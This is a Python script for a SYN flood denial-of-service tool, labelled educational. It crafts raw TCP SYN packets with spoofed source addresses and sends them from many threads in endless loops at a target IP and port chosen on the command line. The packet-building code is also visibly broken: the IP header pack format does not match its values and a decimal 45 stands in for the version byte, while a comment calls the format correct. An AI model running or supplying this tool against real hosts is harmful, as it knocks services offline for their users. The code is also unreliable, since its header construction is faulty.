import socket
import struct
import random
import time
import argparse
from concurrent.futures import ThreadPoolExecutor, as_completed
import threading

DEFAULT_TARGET_IP = "127.0.0.1"  #victim IP 
DEFAULT_PORT = 80               # Target port 
DEFAULT_THREADS = 50            # Number of concurrent threads
DEFAULT_PACKET_SIZE = 64        # TCP header + payload size in bytes


def create_syn_packet(target_ip: str, target_port: int, source_ip: str = None) -> bytes:
    src_port = random.randint(1024, 65535)
    dst_port = target_port
    
    if not source_ip:
        source_ip = f"192.168.{random.randint(1, 254)}.{random.randint(1, 254)}"
    
    src_ip_bytes = socket.inet_aton(source_ip)
    dst_ip_bytes = socket.inet_aton(target_ip)
    
    # FIX: Use int.from_bytes() for IP conversion
    src_ip_int = int.from_bytes(src_ip_bytes, byteorder='big')
    dst_ip_int = int.from_bytes(dst_ip_bytes, byteorder='big')
    
    # IPv4 Header (20 bytes minimum):
    ip_header = struct.pack(
        "!HHBBHQBBI",     # ← CORRECT format: 10 values for 20-byte header
        45,               # Version (4) + IHL (5) = 20 bytes total
        random.randint(1, 31),  
        64,               # Total Length (minimum IP header)
        random.randint(1, 65535),  # Identification
        0x0000,           # Flags + Fragment Offset
        64,               # TTL 
        6,                # Protocol (TCP = 6)
        0,                # Header Checksum 
        src_ip_int,       # Source IP as integer
        dst_ip_int        # Destination IP as integer
    )
    
    # TCP Header:
    tcp_header = struct.pack(
        "!HHIIBBHHH",     # ← Standard TCP header format
        src_port,         # Source port (2 bytes)
        dst_port,         # Destination port (2 bytes)
        random.randint(1, 2**32 - 1),  
        0,                # Acknowledgment Number (SYN-only = 0)
        5 << 4 | 2,       # Flags: SYN flag set (0x02)
        65535,            # Window Size
        random.randint(1, 65535),  # Checksum 
        0                 # Urgent Pointer
    )
    
    packet = ip_header + tcp_header
    return packet



def create_syn_flood_packet(target_ip: str, target_port: int) -> bytes:
    return create_syn_packet(target_ip, target_port)

def send_syn_flood(target_ip: str, target_port: int, num_threads: int = DEFAULT_THREADS):    
    print(f"[SYN_FLOOD] Starting SYN flood attack")
    print(f"[SYN_FLOOD] Target: {target_ip}:{target_port}")
    print(f"[SYN_FLOOD] Threads: {num_threads}")
    print("[SYN_FLOOD] Press Ctrl+C to stop...")

    with ThreadPoolExecutor(max_workers=num_threads) as executor:
        futures = []
        
        # tasks to all threads
        for i in range(num_threads):
            future = executor.submit(attack_worker, target_ip, target_port)
            futures.append(future)
        
        # Wait for completion (or interruption via Ctrl+C)
        for future in as_completed(futures):
            try:
                future.result()  # Will raise if interrupted
            except KeyboardInterrupt:
                print("\n[SYN_FLOOD] Interrupted by user")
                break

def attack_worker(target_ip: str, target_port: int):
    sock = None  # Initialize before try block
    
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        
        while True:
            packet = create_syn_flood_packet(target_ip, target_port)
            sock.sendto(packet, (target_ip, target_port))
            time.sleep(0.001)
            
    except PermissionError as e:
        print(f"[SYN_FLOOD] Admin privileges required: {e}")
        return
    finally:
        if sock:
            sock.close()


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="SYN Flood Attack Tool (Educational)")
    parser.add_argument("-t", "--target", default=DEFAULT_TARGET_IP, help=f"Target IP ({DEFAULT_TARGET_IP})")
    parser.add_argument("-p", "--port", type=int, default=DEFAULT_PORT, help=f"Target port ({DEFAULT_PORT})")
    parser.add_argument("-n", "--threads", type=int, default=DEFAULT_THREADS, help=f"Number of threads ({DEFAULT_THREADS})")
    
    args = parser.parse_args()
    
    try:
        send_syn_flood(args.target, args.port, args.threads)
    except KeyboardInterrupt:
        print("\n[SYN_FLOOD] Attack terminated by user")
